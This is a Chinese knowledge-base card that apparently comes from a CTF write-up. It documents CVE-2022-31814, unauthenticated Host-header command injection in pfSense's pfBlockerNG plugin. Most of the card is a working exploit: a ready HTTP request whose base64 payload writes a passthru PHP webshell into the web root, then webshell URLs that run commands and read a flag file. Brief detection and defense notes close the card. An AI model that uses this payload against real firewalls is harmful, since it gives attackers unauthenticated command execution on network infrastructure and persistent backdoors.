---
id: web-php-rce-pfsense-pfblockerng-host-header-command-injection-webshell
title: pfSense pfBlockerNG index.php Host 头命令注入写 passthru webshell（CVE-2022-31814）：单引号闭合 + base64|php 落盘，find/cat 取 flag
type: scenario
domain: web
path: web/php/rce
technique: pfblockerng-host-header-single-quote-command-injection-webshell
tags:
- php
- command-injection
- host-header
- pfsense
- pfblockerng
- webshell
- cve-2022-31814
cve:
- CVE-2022-31814
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1041
  verified_at: '2026-12-10T13:08:50+08:00'
  notes: 45/45 图全部读取核对；pcap 中 Host 单引号闭合注入、base64|python3.8 解码写 system_advanced_control.php passthru 马、c=ls/find/cat 取 /home/ctfer/flag.txt 均与图1-6一致；pfsense3 的 config.xml 实际元素为 ipsecpsk，已修正卡中 pre-shared-key 表述；CVE-2022-31814 为公开信息匹配（原文未点名），原文无版本声明故未设 affected_versions；其余 WEB/取证题为常规或既有卡覆盖，skipped 成立
url: /docs/web/php/rce/web-php-rce-pfsense-pfblockerng-host-header-command-injection-webshell/
draft: false
kb_aliases:
- pfBlockerNG RCE
- pfSense Host 头注入
- CVE-2022-31814
- 'Host: '' *; echo base64 | php 注入'
- passthru webshell
- pfblockerng/www/index.php
---

## 一句话结论

pfSense 的 pfBlockerNG 插件页面 `/pfblockerng/www/index.php` 在未认证情况下把 HTTP `Host` 头拼进 shell 命令，攻击者用 `Host: ' *; echo '<base64>'|python3.8 -m base64 -d | php; '` 闭合单引号并注入命令，把 `<?php print(passthru($_GET["c"]));?>` 写入 Web 根目录（如 `/usr/local/www/system_advanced_control.php`），随后访问该文件以 `?c=` 参数执行任意系统命令，原文用 `find / -name "flag*"` 与 `cat /home/ctfer/flag.txt` 取证。

## 原理

- **注入点**：pfBlockerNG 的 `index.php` 把客户端可控的 `Host` 头作为参数拼进系统命令（用于 DNSBL/别名等处理）后交给 shell 执行，未做引号转义或字符过滤。`Host` 是攻击者完全可控的请求头，无需登录即可到达该页面。
- **闭合方式**：命令模板把 Host 放在单引号内，payload 以 `' *;` 开头：`'` 提前闭合字符串，` *` 作为原命令的剩余参数/通配符使原命令仍能正常解析，`;` 开始执行注入的命令，结尾 `; '` 再用一个单引号与模板尾部配对，保证整行 shell 语法完整。
- **为什么用 base64 管道**：直接内联 PHP 代码会受引号、空格、特殊字符和传输层限制；先 `echo '<base64>'`，再 `|python3.8 -m base64 -d | php`，由 PHP 解释器执行解码后的代码，既规避字符过滤又保持 payload 紧凑。解码内容为一段 PHP：`fopen("/usr/local/www/system_advanced_control.php","w")` 写入 `<?php print(passthru($_GET["c"]));?>`，即一个以 GET 参数执行系统命令的 webshell。
- **盲注入的确认**：请求返回 `200 OK` 和正常 GIF 内容（页面本来输出图片），看不到命令回显；但文件已被写入 Web 根目录，直接访问新 webshell 即可验证。pfSense WebGUI 的 PHP 进程权限较高（pfSense 管理界面通常以 root 运行），因此落盘与命令执行权限充足，原文能遍历 `/` 并读 `/home/ctfer/flag.txt`。
- **边界**：需要目标安装并启用了存在缺陷版本的 pfBlockerNG，且 `/pfblockerng/www/index.php` 可从攻击者位置访问；若 WebGUI 仅对管理网段开放、WAF 过滤 Host 中的引号/分号、或 Web 目录不可写，则链条中断。Host 头在部分反代/负载均衡下可能被重写，需要直连或确认透传。

## 触发条件

- pfSense 防火墙启用 pfBlockerNG 插件（CVE-2022-31814 影响范围内）。
- `/pfblockerng/www/index.php` 对攻击者可达（WebGUI 暴露面）。
- `Host` 头原样进入命令模板（无反代重写、无 Host 白名单校验）。
- Web 进程对目标目录（如 `/usr/local/www`）有写权限，且 PHP 可被调用（`php`/`python3.8` 存在，原文环境满足）。
- 写入的 webshell 路径可被外部访问（同一 WebGUI 端口）。

## 利用步骤

1. 确认目标为 pfSense + pfBlockerNG：访问 `/pfblockerng/www/index.php` 观察响应（正常返回 GIF/图片）。
2. 生成 PHP 写马 payload：`<?$a=fopen("/usr/local/www/system_advanced_control.php","w") or die();$t='<?php print(passthru( $_GET["c"]));?>';fwrite($a,$t);fclose($a);?>`，整体 base64 编码。
3. 发送带注入 Host 的请求（Host 值形如 `' *; echo '<base64>'|python3.8 -m base64 -d | php; '`），收到 200/GIF 即命令已执行。
4. 访问 `http://<target>/system_advanced_control.php?c=id` 验证命令执行；`c=ls` 查看 Web 根目录。
5. 取证：`c=find / -name "flag*" 2>/dev/null`、`c=cat /home/ctfer/flag.txt` 取 flag；可进一步读 `/cf/conf/config.xml` 等配置（另题中 IPsec PSK 即在 config.xml 的 `<pre-shared-key>`）。
6. 清理：删除写入的 webshell 文件，避免留后门。

## PoC

```http
GET //pfblockerng/www/index.php HTTP/1.1
Host: ' *; echo 'PD8kYT1mb3BlbigiL3Vzci9sb2NhbC93d3cvc3lzdGVtX2FkdmFuY2VkX2NvbnRyb2wucGhwIiwidyIpIG9yIGRpZSgpOyR0PSc8P3BocCBwcmludChwYXNzdGhydSggJF9HRVRbImMiXSkpOz8+Jztmd3JpdGUoJGEsJHQpO2ZjbG9zZSggJGEpOz8+'|python3.8 -m base64 -d | php; '
User-Agent: python-requests/2.28.1
Accept: */*
Connection: keep-alive
```

```text
# 解码后的 PHP（写入的 webshell）
<?$a=fopen("/usr/local/www/system_advanced_control.php","w") or die();
$t='<?php print(passthru( $_GET["c"]));?>';
fwrite($a,$t);fclose($a);?>
```

```text
http://<target>/system_advanced_control.php?c=ls
http://<target>/system_advanced_control.php?c=find%20/%20-name%20%22flag*%22%202%3E/dev/null
http://<target>/system_advanced_control.php?c=cat%20/home/ctfer/flag.txt
```

说明：原文从 pcap 中提取到同一请求并复现成功；payload 中的 `python3.8`/路径需按目标环境调整。未在本地复跑。

## 变体与关联

- 取证变体（同文章 pfsense1/pfsense3）：流量包中直接找到该 Host 注入请求，base64 解码即得攻击者命令与 flag；受控机上 `find / -name "*config.xml"` 可定位 `/cf/conf/config.xml`，其中用户条目下的 `<ipsecpsk>` 即该用户的 IPsec 预共享密钥。
- 变体：写入的 webshell 可换成一句话/加密马；也可不落盘而直接 `echo ...|php` 执行一次性命令（无回显，需带外）。
- 关联：[[web-php-rce-command-name-blacklist-equivalent-rewrites]]（命令注入绕过）、[[web-generic-crlf-php-fsockopen-host-header-injection]]（Host 头进入命令/请求的另一场景）。
- 边界：Host 头注入在反代/HTTP2 下可能被规范化；pfBlockerNG 升级后该段代码已修复，需按目标版本判断。

## 检测与防御

- 检测：Web 访问日志中 Host 头含 `'`、`;`、`|`、`$(`、`base64` 等元字符；`/pfblockerng/www/index.php` 出现非正常浏览器 User-Agent（如 python-requests）；Web 根目录新增 `system_advanced_control.php` 等异常文件；进程树出现 `php`/`python3.8` 由 Web 服务派生执行 base64 解码。
- 防御：升级 pfBlockerNG 至修复版本；pfSense WebGUI 仅对管理网段开放、禁用公网访问；WAF/反向代理校验 Host 格式并拒绝元字符；Web 目录只读/文件完整性监控；限制 Web 进程权限并监控异常文件写入。
